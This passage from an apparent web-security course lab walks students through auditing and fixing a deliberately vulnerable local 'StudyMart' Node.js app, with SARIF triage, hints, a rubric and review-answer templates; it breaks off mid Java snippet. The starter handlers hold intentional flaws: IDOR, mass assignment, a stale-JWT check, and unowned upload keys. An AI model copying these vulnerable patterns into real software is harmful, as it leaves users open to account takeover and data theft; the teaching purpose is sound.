<div class="lz-step"><span class="lz-k">Stage 4 · 10.1–10.3</span><span class="lz-t">Root Fix &amp; CI Gate</span><span class="lz-d">Fix every bug at the server source of truth, re-run the 12-check audit until <code>12/12 PASS</code>, and lock it with <code>node:test</code>.</span></div>
<div class="lz-step"><span class="lz-k">Stage 5 · 10.4</span><span class="lz-t">R-E-F-T &amp; Milestone 10</span><span class="lz-d">Present concise R-E-F-T / STAR-S answers for your PR reviewer or interviewer, then run the full process on your own course project.</span></div>
</div>

<p><strong>The attacker’s angle — why skipping any one stage causes real breaches:</strong> Every stage in this lab mirrors a failure mode proven in documented public incidents:</p>
<ul>
<li><strong>Skipped executable config &amp; patching checks — Equifax (2017, <code>CVE-2017-5638</code>, Apache Struts):</strong> The patch for <code>CVE-2017-5638</code> had been available since March 2017, yet the public dispute portal remained unpatched and internal scans failed to detect it, exposing massive sensitive consumer records (<a href="/courses/web-security/learn?lessonSlug=sec-10-1-checklist">Lesson 10.1</a>).</li>
<li><strong>Misconfigured edge + overly broad permissions — Capital One (2019, SSRF to AWS metadata <code>169.254.169.254</code>):</strong> A misconfigured WAF combined with SSRF and broad IAM roles let an attacker read temporary credentials and cloud storage buckets (<a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Lesson 6.1</a>).</li>
<li><strong>SQL injection in commercial software — MOVEit Transfer (2023, <code>CVE-2023-34362</code>, Progress Software):</strong> A critical SQL injection flaw (<strong>A05:2025 Injection</strong>, formerly A03:2021) compromised enterprise deployments worldwide, proving why automated <strong>SAST/DAST</strong> (Static/Dynamic Application Security Testing — scanning source code vs. probing a running app; <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Lesson 10.2</a>) and parameterized queries must never be skipped.</li>
<li><strong>Single-layer trust failure — Next.js Middleware Authorization Bypass (March 2025, <code>CVE-2025-29927</code> / <code>GHSA-f82v-jwr5-mffw</code>):</strong> Relying solely on <code>middleware.ts</code> without server-side per-handler authorization failed when a crafted <code>x-middleware-subrequest</code> header bypassed middleware on vulnerable versions (<a href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">Lesson 10.3</a>).</li>
</ul>

<div class="note-ct"><strong>Why StudyMart’s bugs look so familiar (from real student-project findings):</strong> Three of StudyMart’s nastiest manual-review bugs are modelled directly on real findings logged in a production student project (no live domain named; exact severity preserved): (1) bumping <code>roleVersion</code> on password change while REST routes and <code>/auth/refresh</code> never compared the JWT’s version against the database (leaving stolen tokens refreshable for up to 30 days until centralized <code>401 SESSION_REVOKED</code> checks and DB tests were added); (2) two <strong>presigned URL</strong> (a short-lived signed URL issued by the backend so clients upload directly to cloud storage like S3/R2; <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Lesson 6.2</a>) upload routes signing client-supplied <strong>MIME</strong> (Multipurpose Internet Mail Extensions — the HTTP <code>Content-Type</code> label such as <code>image/svg+xml</code> or <code>application/pdf</code>) types directly (HTML/SVG/JS) and an upload-complete route accepting another user’s object key without checking ownership (reproduced in a local MinIO lab, no production exploitation observed; fixed with a shared safe content-type downgrader and <code>keyBelongsToUser</code>); and (3) baking a third-party key into <code>NEXT_PUBLIC_*</code> instead of proxying it on the backend (<a href="/courses/web-security/learn?lessonSlug=sec-7-4-frontend">Lesson 7.4</a>). Every one of these escaped naive happy-path testing — and every one is caught by Chapter 10’s combined workflow.</div>

<h3>2. Required Lab 10 tasks (5 numbered deliverables)</h3>
<p>Complete all five tasks below in order using the starter scripts in <code>chay/sec-10-5-lab/</code>. Do not jump straight to the reference solution — attempt each stage yourself first so the diagnostic reflexes stick.</p>
<ol>
<li><strong>Task 1 — Capture the failing 12-check baseline (Lesson 10.1):</strong> Run <code>node chay/sec-10-5-lab/01-starter-studymart-audit.mjs</code> locally, inspect all 12 <code>[FAIL]</code> items across static config (<code>CHK-01..03</code>), live HTTP (<code>HTTP-01..02</code>), DAST-class probes (<code>SCAN-01..02</code>), and manual client-trust probes (<code>REV-01..05</code>), and map each finding to OWASP Top 10:2025 (with 2021 cross-reference where slots changed).</li>
<li><strong>Task 2 — Triage the multi-tool SARIF 2.1.0 report (Lesson 10.2):</strong> Run <code>node chay/sec-10-5-lab/02-sarif-triage-starter.mjs</code>. Verify why 3 findings are active True Positives, why 2 suppressions are valid False Positives, why 1 waiver (<code>fp-zap-missing-csp</code>) must be re-opened as blocking because <code>expiresOn</code> passed, and explain why the 5 <code>[FN-MANUAL]</code> business-logic flaws produced zero scanner alerts.</li>
<li><strong>Task 3 — Trace dataflows and fix all 12 defects at the root (Lessons 10.1–10.3):</strong> Copy <code>01-starter-studymart-audit.mjs</code> to your own working file (or patch a local copy) and fix every static config, HTTP header/CORS, SQLi/XSS, pricing/quantity, IDOR, mass assignment, <code>role_version</code> JWT revocation, and presigned upload ownership bug until all checks print <code>12/12 PASS -&gt; Release Gate: APPROVED</code>. <em>(JWT design note: the minimal lab token omits <code>exp</code> for brevity, but production JWTs must always carry a short <code>exp</code> — e.g., 5–15 minutes — verified on the server; also note that <code>role_version</code> revokes all sessions for the entire user at once, whereas single-device logout requires a server-side <code>sessions</code> table or per-token <code>jti</code> revocation.)</em></li>
<li><strong>Task 4 — Lock every fix into an automated CI gate (Lessons 10.1 &amp; 10.3):</strong> Write a <code>node:test</code> suite verifying all server-side defenses plus the SARIF triage gate (passing only when active TPs = 0 and no waiver is expired), and run it with <code>node --test --test-reporter=spec</code>.</li>
<li><strong>Task 5 — Prepare a crisp R-E-F-T &amp; STAR-S defense (Lesson 10.4):</strong> Write short 4-line <strong>R-E-F-T</strong> summaries for at least 3 StudyMart bugs (including 1 scanner finding and 2 manual client-trust findings) plus one 60-second <strong>STAR-S</strong> story ready for an OJT or capstone panel.</li>
</ol>

<p>The diagram below shows how the four verification layers fit together on StudyMart so no single blind spot can sink the release:</p>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Layer 1 · Config &amp; Secrets (10.1)</span><span class="lz-v">Static checks on <code>next.config.mjs</code>, <code>Dockerfile</code> (pinned tag + non-root <code>USER</code>), and zero secrets in <code>NEXT_PUBLIC_*</code>.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 2 · HTTP Edge &amp; DAST (10.1 + 10.2)</span><span class="lz-v">Live probes for <code>nosniff</code>, <code>X-Frame-Options</code>, strict <code>CSP</code>, explicit CORS allow-list, SQLi UNION, and Reflected XSS.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 3 · SARIF Triage Gate (10.2)</span><span class="lz-v">Unified CodeQL + Semgrep + ZAP SARIF 2.1.0 review enforcing owner-signed, expiring False Positive waivers — expired waivers automatically fail CI.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 4 · Server Truth &amp; Regression CI (10.3 + 10.4)</span><span class="lz-v">Manual dataflow fixes (DB pricing, <code>owner_id</code> scoping, DTO allow-list, <code>role_version</code> check, safe upload type/key) locked in <code>node:test</code> and explainable via R-E-F-T.</span></div>
</div>

<h3>3. Runnable starter code: Vulnerable StudyMart app &amp; SARIF 2.1.0 triage</h3>

<div class="callout warn"><strong>Ethics &amp; safety rule for all demos in this lab:</strong> Every script in <code>chay/sec-10-5-lab/</code> binds strictly to <code>127.0.0.1</code> (ports <code>18581</code>–<code>18583</code>), uses an in-memory SQLite database plus a temporary directory created via <code>fs.mkdtempSync</code>, and shuts down and deletes temporary files in <code>finally</code> / <code>test.after</code>. Never run SQLi, XSS, IDOR, or upload-hijack probes against any server, university portal, or production site without explicit written authorization.</div>

<p><strong>Quick Node.js syntax reminder before running:</strong> Built-in <code>node:sqlite</code> (<code>DatabaseSync</code>) runs without extra flags on Node &ge; 22.13 / 23.4 (printing an <code>ExperimentalWarning</code> is normal; on Node 22.5–22.12 pass <code>--experimental-sqlite</code>). <code>Buffer.from(str, 'base64url')</code> encodes or decodes URL-safe Base64 used in JWTs, and <code>crypto.timingSafeEqual(bufA, bufB)</code> compares equal-length secret/signature buffers in constant time so response timing cannot leak bytes. Notice also that our local teaching scripts hand-craft a tiny HMAC-SHA256 JWT helper to require zero <code>npm install</code>; in real production apps, use a vetted library such as <code>jose</code> or <code>jsonwebtoken</code> with an explicit <code>algorithms</code> allow-list.</p>

<p><strong>Starter Script 1 — Run the vulnerable StudyMart baseline (<code>chay/sec-10-5-lab/01-starter-studymart-audit.mjs</code>):</strong> Below are the vulnerable handlers and audit driver (full runnable script is in <code>chay/sec-10-5-lab/01-starter-studymart-audit.mjs</code>):</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-5-lab/01-starter-studymart-audit.mjs (core vulnerable handlers + audit summary)</span>
<span class="tok-comment">// Run: node chay/sec-10-5-lab/01-starter-studymart-audit.mjs</span>
import http from 'node:http';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import crypto from 'node:crypto';
import { DatabaseSync } from 'node:sqlite';

const PORT = 18581;
const JWT_SECRET = 'lab10-starter-secret-do-not-hardcode';

function verifyTokenVulnerable(token) {
  if (!token) return null;
  const parts = token.split('.');
  if (parts.length !== 3) return null;
  const expected = crypto.createHmac('sha256', JWT_SECRET)
    .update(&#96;&#36;{parts[0]}.&#36;{parts[1]}&#96;).digest('base64url');
  if (parts[2] !== expected) return null;
  <span class="tok-comment">// BUG (REV-04): verifies signature only — never compares rv with db.role_version!</span>
  return JSON.parse(Buffer.from(parts[1], 'base64url').toString('utf8'));
}

<span class="tok-comment">// Inside HTTP handler (127.0.0.1:18581) — real vulnerable excerpts:</span>
<span class="tok-comment">// Also vulnerable in the same file: reflected CORS Origin + Credentials, string-concat SQLi, raw HTML /preview, client unitPrice * qty</span>

if (req.method === 'GET' &amp;&amp; url.pathname.startsWith('/api/orders/')) {
  const orderId = url.pathname.split('/').pop();
  <span class="tok-comment">// BUG (REV-02 IDOR): fetches by id without checking owner_id = claims.sub</span>
  const order = db.prepare('SELECT * FROM orders WHERE id = ?').get(orderId);
  res.writeHead(order ? 200 : 404, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify(order || { error: 'NOT_FOUND' }));
  return;
}

if (req.method === 'PATCH' &amp;&amp; url.pathname === '/api/profile') {
  const body = await readJson(req);
  <span class="tok-comment">// BUG (REV-03 Mass Assignment): updates role directly from client body</span>
  const nextName = body.displayName ?? 'An Nguyen';
  const nextRole = body.role ?? claims.role;
  db.prepare('UPDATE users SET display_name = ?, role = ? WHERE id = ?').run(nextName, nextRole, claims.sub);
}

if (req.method === 'POST' &amp;&amp; url.pathname === '/api/uploads/presign') {
  const body = await readJson(req);
  <span class="tok-comment">// BUG (REV-05a): signs raw client contentType directly (allows image/svg+xml)</span>
  const objectKey = &#96;uploads/&#36;{claims.sub}/&#36;{body.filename}&#96;;
  res.end(JSON.stringify({ objectKey, signedContentType: body.contentType }));
}

if (req.method === 'POST' &amp;&amp; url.pathname === '/api/uploads/complete') {
  const body = await readJson(req);
  <span class="tok-comment">// BUG (REV-05b): checks only ^uploads/ prefix, never verifies key ownership!</span>
  if (!/^uploads&#92;//.test(body.objectKey || '')) { res.writeHead(400); res.end(); return; }
  db.prepare('INSERT OR REPLACE INTO uploads VALUES (?, ?, ?)').run(body.objectKey, claims.sub, 'application/octet-stream');
}</code></pre>

<p>Real output when running <code>node chay/sec-10-5-lab/01-starter-studymart-audit.mjs</code>:</p>
<div class="out">=== LAB 10 STARTER AUDIT: StudyMart (VULNERABLE BASELINE) ===
[FAIL] CHK-01 (10.1-Static) -&gt; next.config.mjs exposes poweredByHeader &amp; wildcard remotePatterns
[FAIL] CHK-02 (10.1-Static) -&gt; Dockerfile uses :latest and runs as root
[FAIL] CHK-03 (10.1-Static) -&gt; Frontend references NEXT_PUBLIC_PAYMENT_WEBHOOK_SECRET
[FAIL] HTTP-01 (10.1-HTTP) -&gt; Missing nosniff / CSP headers
[FAIL] HTTP-02 (10.1-HTTP) -&gt; Reflected arbitrary Origin with Credentials: true
[FAIL] SCAN-01 (10.2-DAST) -&gt; SQLi UNION dumped users (3 rows)
[FAIL] SCAN-02 (10.2-DAST) -&gt; Reflected raw &lt;script&gt; tag in /preview
[FAIL] REV-01 (10.3-Manual) -&gt; Tampered order accepted with totalVnd=-5000
[FAIL] REV-02 (10.3-Manual) -&gt; IDOR read Binh order status=200 owner=u-binh
[FAIL] REV-03 (10.3-Manual) -&gt; Mass assignment escalated An to role=admin
[FAIL] REV-04 (10.3-Manual) -&gt; Old JWT still worked after password change (status=200, db_rv=2)
[FAIL] REV-05 (10.3-Manual) -&gt; Signed image/svg+xml; complete hijacked Binh key status=200
Baseline Score: 0/12 PASS -&gt; Release Gate: BLOCKED</div>

<p><strong>Two quick boundary reminders before patching:</strong> (1) <strong>CORS is enforced only by browsers</strong> — an explicit allow-list stops hostile web pages from reading cross-origin responses inside a victim’s browser, but it does <em>not</em> block <code>curl</code>, scripts, or direct API calls, so CORS never replaces authentication or authorization (<a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">Lesson 5.2</a>). (2) <strong><code>escapeHtml</code> only protects HTML text-node context</strong> (such as <code>&lt;p&gt;...&lt;/p&gt;</code>) — it is <em>not</em> sufficient inside unquoted HTML attributes, inline <code>&lt;script&gt;</code> blocks, or URL sinks like <code>href="javascript:..."</code> (<a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">Lesson 2.2</a>).</p>

<p><strong>Starter Script 2 — Run the SARIF 2.1.0 multi-tool triage report (<code>chay/sec-10-5-lab/02-sarif-triage-starter.mjs</code>):</strong> This script simulates the combined output of CodeQL, Semgrep, and ZAP against a team <code>triage-baseline.json</code>, matching each alert by its <strong>fingerprint</strong> (a stable hash/ID assigned to one specific finding across runs so waivers stay attached even if line numbers shift; <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Lesson 10.2</a>). Its core <code>evaluateSarifGate</code> function is exported so our CI test suite in Reference Script 4 imports and tests the exact same gate code:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-5-lab/02-sarif-triage-starter.mjs (exported SARIF 2.1.0 triage gate)</span>
<span class="tok-comment">// Run: node chay/sec-10-5-lab/02-sarif-triage-starter.mjs</span>
export const EVAL_DATE = '2026-12-01';

<span class="tok-comment">// Team baseline entries must carry owner, reason, and expiresOn (YYYY-MM-DD):</span>
<span class="tok-comment">// - 'fp-seed-static-sql': FALSE_POSITIVE, expiresOn: '2027-06-01' (valid)</span>
<span class="tok-comment">// - 'fp-test-fixture-html': FALSE_POSITIVE, expiresOn: '2027-06-01' (valid)</span>
<span class="tok-comment">// - 'fp-zap-missing-csp': ACCEPTED_TEMP_RISK, expiresOn: '2026-03-01' (EXPIRED!)</span>

export function evaluateSarifGate(parsed, baseline, evalDate = EVAL_DATE) {
  const blocking = [], validSuppressed = [], expired = [];
  for (const run of parsed.runs) {
    const tool = run.tool.driver.name;
    for (const r of run.results) {
      const fp = r.fingerprints.primary;
      const uri = r.locations[0].physicalLocation.artifactLocation.uri;
      const line = r.locations[0].physicalLocation.region.startLine;
      const entry = baseline[fp];

      if (!entry) {
        blocking.push({ tool, ruleId: r.ruleId, fp, loc: &#96;&#36;{uri}:&#36;{line}&#96;, status: 'ACTIVE_TP' });
      } else if (entry.expiresOn &lt; evalDate) {
        expired.push({ tool, ruleId: r.ruleId, fp, loc: &#96;&#36;{uri}:&#36;{line}&#96;, expiresOn: entry.expiresOn });
      } else {
        validSuppressed.push({ tool, ruleId: r.ruleId, fp, owner: entry.owner, expiresOn: entry.expiresOn });
      }
    }
  }
  const totalBlocking = blocking.length + expired.length;
  return { verdict: totalBlocking === 0 ? 'PASS' : 'FAIL', totalBlocking, blocking, expired, validSuppressed };
}</code></pre>

<p>Real output when running <code>node chay/sec-10-5-lab/02-sarif-triage-starter.mjs</code>:</p>
<div class="out">=== LAB 10 SARIF 2.1.0 TRIAGE REPORT (Eval Date: 2026-12-01) ===
Active True Positives (must fix): 3
  [BLOCK-TP] CodeQL | js/sql-injection @ src/routes/materials.ts:42
  [BLOCK-TP] Semgrep | org.nextjs.no-public-secret @ src/frontend/checkout.tsx:1
  [BLOCK-TP] ZAP | 40012-reflected-xss @ http://127.0.0.1:18581/preview:1
Expired Waivers (re-opened as blocking): 1
  [EXPIRED]  ZAP | 10038-csp-missing @ http://127.0.0.1:18581/preview:1 (expired 2026-03-01)
Valid Documented False Positives (suppressed): 2
  [FP-OK]    CodeQL | js/sql-injection (owner=cuong.nguyen, until=2027-06-01)
  [FP-OK]    Semgrep | javascript.express.security.audit.xss.direct-response-write (owner=cuong.nguyen, until=2027-06-01)
Scanner Blind Spots (False Negatives found via 10.3 manual review): 5
  [FN-MANUAL] REV-01: POST /api/orders trusts client unitPrice &amp; negative qty (A06:2025)
  [FN-MANUAL] REV-02: GET /api/orders/:id missing owner_id filter -&gt; IDOR (A01:2025)
  [FN-MANUAL] REV-03: PATCH /api/profile mass assignment updates role=admin (A01:2025)
  [FN-MANUAL] REV-04: Password change bumps role_version but JWT middleware never checks it (A07:2025)
  [FN-MANUAL] REV-05: Upload presign signs image/svg+xml &amp; complete skips key ownership (A01:2025)
SARIF Gate Verdict: FAIL (4 scanner blocking + 5 manual logic bugs)</div>

<div class="pitfall co-tieu-de"><p><strong>Trap — trusting “green scanner CI” when temporary waivers have no expiry date or when business logic was never reviewed.</strong> Look closely at the SARIF output above: even if a team fixed the 3 active True Positives, an expired CSP waiver (<code>2026-03-01</code>) would quietly turn a 2-week shortcut into permanent exposure unless CI checks <code>expiresOn &lt; evalDate</code>. Worse still, CodeQL, Semgrep, and ZAP reported <strong>zero alerts</strong> on all five <code>REV-01..05</code> bugs because scanners cannot guess your business rules (e.g., whether <code>unitPrice</code> belongs to the DB, or whether <code>role_version</code> must match on every REST route). Automated scanning is a floor, never a ceiling.</p></div>

<h3>4. Three-tier hints (try on your own before reading the next tier)</h3>
<p>Work through the tiers one by one. Read Tier 1 first; only move to Tier 2 if you are genuinely stuck, and Tier 3 if you want to verify your fix structure before checking the full solution.</p>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Tier 1 — Direction &amp; mental model</div><div class="lz-nsub">Split the 12 failures into four clean buckets: (a) <strong>Config &amp; Secrets</strong> (<code>CHK-01..03</code>: remove wildcards, root user, and <code>NEXT_PUBLIC_*</code> secrets); (b) <strong>HTTP Edge</strong> (<code>HTTP-01..02</code>: set baseline headers on every response and use an explicit CORS <code>Set</code> allow-list); (c) <strong>Syntax Boundaries</strong> (<code>SCAN-01..02</code>: separate SQL data with <code>?</code> placeholders and HTML-escape untrusted output); (d) <strong>Server as Single Source of Truth</strong> (<code>REV-01..05</code>: never trust client price, role, owner, stale token claims, or raw upload Content-Type/keys).</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Tier 2 — Exact functions, headers, and OWASP 2025 mapping</div><div class="lz-nsub"><code>CHK-01..03</code> + <code>HTTP-01..02</code> map to <strong>A02:2025 Security Misconfiguration</strong> (with <code>CHK-03</code> also flagged as <strong>A02 / secret exposure</strong> to the browser — set <code>poweredByHeader: false</code>, specific CDN host in <code>remotePatterns</code>, <code>FROM node:22.13-alpine</code> + <code>USER node</code>, <code>X-Content-Type-Options: nosniff</code>, <code>X-Frame-Options: DENY</code>, <code>Content-Security-Policy</code>). <code>SCAN-01..02</code> map to <strong>A05:2025 Injection</strong> (formerly A03:2021). Keep in mind that CORS is browser-enforced only (it does not block <code>curl</code> or direct API callers), and <code>escapeHtml</code> only protects HTML text-node context (not unquoted attributes, inline <code>&lt;script&gt;</code> blocks, or <code>javascript:</code> URLs). <code>REV-01</code> maps to <strong>A06:2025 Insecure Design</strong> (validate <code>Number.isInteger(qty) &amp;&amp; qty &gt;= 1 &amp;&amp; qty &lt;= 20</code> and look up <code>price_vnd</code> from <code>materials</code>). <code>REV-02, REV-03, REV-05</code> map to <strong>A01:2025 Broken Access Control</strong>. <code>REV-04</code> maps to <strong>A07:2025 Authentication Failures</strong>.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Tier 3 — Near-solution implementation blueprint</div><div class="lz-nsub">In <code>verifySession(token, db)</code>: check <code>header.alg === 'HS256'</code>, compare signatures with <code>crypto.timingSafeEqual</code> (checking buffer lengths first), query <code>SELECT id, email, role, role_version FROM users WHERE id = ?</code>, and return <code>401 SESSION_REVOKED</code> if <code>claims.rv !== user.role_version</code>. On <code>GET /api/orders/:id</code>: query <code>WHERE id = ? AND owner_id = ?</code> and return <code>404</code>. On <code>PATCH /api/profile</code>: update only <code>display_name</code>. On uploads: write <code>safePresignContentType</code> downgrading HTML/SVG/JS/XML (by MIME <em>or</em> extension) to <code>application/octet-stream</code>, generate server-owned keys <code>uploads/&lt;userId&gt;/&lt;uuid&gt;-&lt;safeName&gt;</code>, and check <code>keyBelongsToUser</code> (rejecting <code>..</code>, <code>&#92;</code>, and foreign prefixes with <code>403 KEY_NOT_OWNED</code>).</div></div></div>
</div>

<div class="pitfall co-tieu-de"><p><strong>Trap — fixing only the obvious endpoint while leaving a sibling path or token-refresh path unprotected.</strong> Remember the real student-project lessons in Lessons <a href="/courses/web-security/learn?lessonSlug=sec-10-1-checklist">10.1</a> and <a href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">10.3</a>: incrementing <code>role_version</code> on password change does nothing if <code>/api/me</code> or <code>/auth/refresh</code> forgets to read it; sanitizing one upload route leaves the app exposed if a second presign endpoint or cleanup cron skips the shared helper. Always trace <em>backward</em> from every sensitive sink (SQL, storage key, session check) to verify every single caller uses the same guard.</p></div>

<h3>5. Grading rubric (total: 10 points)</h3>
<p>Grade your own work honestly against the observable criteria below before ticking the lab complete. Every point requires real output or executable test evidence — never grade by reading code with your eyes alone.</p>

<table>
<thead>
<tr><th>Criterion</th><th>Max pts</th><th>Pass evidence (full points)</th><th>Common reason points are lost</th></tr>
</thead>
<tbody>
<tr><td><strong>1. Static Config &amp; HTTP Edge Hardening (10.1)</strong></td><td><strong>2.0</strong></td><td><code>CHK-01..03</code> and <code>HTTP-01..02</code> all <code>[PASS]</code>: hardened <code>next.config.mjs</code>, pinned non-root <code>Dockerfile</code>, zero <code>NEXT_PUBLIC_*</code> secrets, <code>nosniff</code>/<code>DENY</code>/<code>CSP</code> headers, explicit CORS allow-list.</td><td>Reflecting arbitrary <code>Origin</code> or adding <code>Access-Control-Allow-Origin: *</code> with credentials, or forgetting <code>USER node</code> in Dockerfile.</td></tr>
<tr><td><strong>2. SARIF 2.1.0 Triage &amp; Waiver Discipline (10.2)</strong></td><td><strong>2.0</strong></td><td>All 6 SARIF items sorted accurately (3 TP, 2 valid FP with owner + reason + future date, 1 expired waiver flagged blocking) AND 5 manual FN bugs documented.</td><td>Blanket-suppressing ZAP warnings without expiry dates, or assuming 0 SARIF errors means 0 security bugs.</td></tr>
<tr><td><strong>3. Root-Cause Fixes for Injection &amp; Client-Trust Bugs (10.2 + 10.3)</strong></td><td><strong>3.0</strong></td><td><code>SCAN-01..02</code> and <code>REV-01..05</code> all <code>[PASS]</code>: parameterized SQL, escaped HTML, DB-backed pricing &amp; positive integer qty, <code>owner_id</code> query scoping, DTO allow-list, <code>role_version</code> check returning <code>401 SESSION_REVOKED</code>, safe upload Content-Type + <code>403 KEY_NOT_OWNED</code>.</td><td>Stripping quotes instead of parameterizing SQL; checking <code>qty &gt; 0</code> in frontend only; returning <code>200</code> on old JWT after password change; checking only regex <code>^uploads/</code> on key ownership.</td></tr>
<tr><td><strong>4. Automated <code>node:test</code> CI Regression Gate (10.1 + 10.3)</strong></td><td><strong>1.5</strong></td><td>All 8 tests (<code>LAB10-01..08</code>) pass via <code>node --test --test-reporter=spec</code>, covering both security controls and the SARIF expiry gate, with clean server/DB teardown.</td><td>Tests only check happy paths (status <code>200</code>) without sending attack payloads or asserting negative security cases (<code>400</code>/<code>401</code>/<code>403</code>/<code>404</code>).</td></tr>
<tr><td><strong>5. R-E-F-T &amp; STAR-S Defense (10.4)</strong></td><td><strong>1.5</strong></td><td>Clear 4-part R-E-F-T explanations for at least 3 findings (with accurate OWASP Top 10:2025 slots) + 1 concise STAR-S narrative ready for OJT/capstone Q&amp;A.</td><td>Reciting textbook definitions without naming the concrete exploit, server-side root fix, regression test, or trade-off.</td></tr>
</tbody>
</table>

<h3>6. Defending your review (R-E-F-T &amp; STAR-S) — plus the Spring Boot / Java parallel</h3>
<p>Before jumping to the code solution, compare weak “band-aid” fixes and weak interview answers against root-cause fixes that earn full credit in real code reviews:</p>

<table>
<thead>
<tr><th>Area</th><th>Weak fix / answer (not enough)</th><th>Root-cause fix / strong R-E-F-T answer</th></tr>
</thead>
<tbody>
<tr><td><strong>Expired SARIF waiver</strong></td><td>“Just extend <code>expiresOn</code> by another year so CI turns green before Friday.”</td><td>Re-open the expired CSP finding as blocking, fix the underlying header (<code>Content-Security-Policy</code>), remove the waiver, and lock header presence in <code>LAB10-01</code>.</td></tr>
<tr><td><strong>SQL injection</strong></td><td>“Replace single quotes <code>'</code> with empty strings in <code>q</code>.”</td><td>Use parameterized queries (<code>WHERE title LIKE ?</code>) so SQL syntax and data never mix (<strong>A05:2025</strong>), plus an automated UNION regression test (<code>LAB10-02</code>).</td></tr>
<tr><td><strong>Checkout pricing</strong></td><td>“Disable negative numbers in the React <code>&lt;input min=1&gt;</code> box.”</td><td>Validate <code>Number.isInteger(qty) &amp;&amp; qty &gt;= 1 &amp;&amp; qty &lt;= 20</code> on the server and look up authoritative <code>price_vnd</code> strictly from the DB (<strong>A06:2025</strong>), ignoring any client <code>unitPrice</code>.</td></tr>
<tr><td><strong>JWT revocation</strong></td><td>“Delete the JWT from <code>localStorage</code> when the user changes their password.”</td><td>Deleting client storage does not invalidate a stolen copy; always give access JWTs a short <code>exp</code> (e.g., 5–15 min), increment <code>role_version</code> in DB and enforce <code>claims.rv === user.role_version</code> on every protected route and refresh path (<code>401 SESSION_REVOKED</code>, <strong>A07:2025</strong>). Because <code>role_version</code> revokes all sessions per user, use a <code>sessions</code> table or <code>jti</code> if you need single-device logout.</td></tr>
<tr><td><strong>Presigned upload</strong></td><td>“Check <code>/^uploads&#92;//.test(objectKey)</code> and trust client <code>Content-Type</code>.”</td><td>Downgrade active types (HTML/SVG/JS/XML by MIME or extension) to <code>application/octet-stream</code> via one shared helper, generate server-controlled UUID keys under <code>uploads/&lt;userId&gt;/</code>, and enforce <code>keyBelongsToUser</code> (<code>403 KEY_NOT_OWNED</code>) in complete and cleanup paths.</td></tr>
</tbody>
</table>

<p><strong>Two model R-E-F-T answers you can adapt directly for StudyMart:</strong></p>
<ul>
<li><strong>REV-04 (Stale JWT after password change):</strong> <em>(R)</em> Broken session invalidation (<strong>A07:2025 Authentication Failures</strong>) — password change bumped <code>role_version</code> in SQLite, yet JWT auth middleware verified only the HMAC signature. <em>(E)</em> An attacker holding a leaked JWT continues reading <code>GET /api/me</code> and calling protected APIs even after the victim resets their password. <em>(F)</em> Centralized <code>verifySession</code> enforces <code>alg === 'HS256'</code>, constant-time signature check, and <code>claims.rv === user.role_version</code>, returning <code>401 SESSION_REVOKED</code> while issuing a fresh token only to the active session. In production, every access JWT must also carry a short <code>exp</code> (e.g., 5–15 min) verified on the server; note that <code>role_version</code> revokes all sessions for the entire user at once — for per-device logout, use a server-side <code>sessions</code> table or per-token <code>jti</code> tracking. <em>(T)</em> Locked in <code>LAB10-06</code>; trade-off is one lightweight DB/Redis lookup per request (or short-lived access tokens + versioned refresh checks).</li>
<li><strong>REV-05 (Unsafe presign Content-Type &amp; unowned upload key):</strong> <em>(R)</em> Broken object-level ownership and unsafe active content signing (<strong>A01:2025 Broken Access Control</strong> / <strong>A05:2025 Injection</strong>). <em>(E)</em> Student An requests a presigned URL for <code>image/svg+xml</code> (enabling stored script execution if served inline on the media origin) and passes <code>uploads/u-binh/notes.pdf</code> to <code>/api/uploads/complete</code> to hijack Binh’s file record. <em>(F)</em> Shared <code>safePresignContentType</code> downgrades HTML/SVG/JS/XML to <code>application/octet-stream</code>, presign generates a server-owned UUID key under <code>uploads/&lt;userId&gt;/</code>, and <code>/complete</code> verifies <code>keyBelongsToUser</code> (<code>403 KEY_NOT_OWNED</code>). <em>(T)</em> Locked in <code>LAB10-07</code>; note that existing legacy uploads in a real bucket also need a one-time prefix audit.</li>
</ul>

<p><strong>On the Spring Boot / Java side:</strong> If your OJT project runs Spring Boot 3 / Spring Security 6, the exact same server-as-source-of-truth rules apply — use immutable Java <code>record</code> DTOs with Bean Validation (<code>@Min</code>/<code>@Max</code>/<code>@NotBlank</code>) to eliminate mass assignment and negative quantities, extract the authenticated principal via <code>@AuthenticationPrincipal Jwt</code> instead of request fields, and scope repository queries by both <code>id</code> and <code>ownerId</code>. <em>(Illustrative snippet — not executed in this Node.js lab; mirrors the exact behavior of StudyMart’s hardened Node handlers below. In a standard Java project, place each <code>public</code> type in its own <code>.java</code> file.)</em></p>

<pre><code class="language-java"><span class="tok-comment">// Illustrative Spring Boot 3 / Java 21 parallel (not executed in this Node.js lab)</span>
<span class="tok-comment">// 1) CreateOrderDto.java — immutable record prevents mass assignment &amp; negative qty</span>
public record CreateOrderDto(
    @NotBlank String materialId,
    @Min(1) @Max(20) int qty
) {}

<span class="tok-comment">// 2) StudyMartOrderController.java — server looks up DB price &amp; scopes by JWT subject</span>
@RestController
@RequestMapping("/api/orders")
public class StudyMartOrderController {
  private final MaterialRepository materials;
  private final OrderRepository orders;

  public StudyMartOrderController(MaterialRepository materials, OrderRepository orders) {
    this.materials = materials;
    this.orders = orders;
  }

  @PostMapping
  public ResponseEntity&lt;OrderReceipt&gt; create(
      @Valid @RequestBody CreateOrderDto dto,
      @AuthenticationPrincipal Jwt jwt) {
    String userId = jwt.getSubject();
    Material item = materials.findById(dto.materialId())
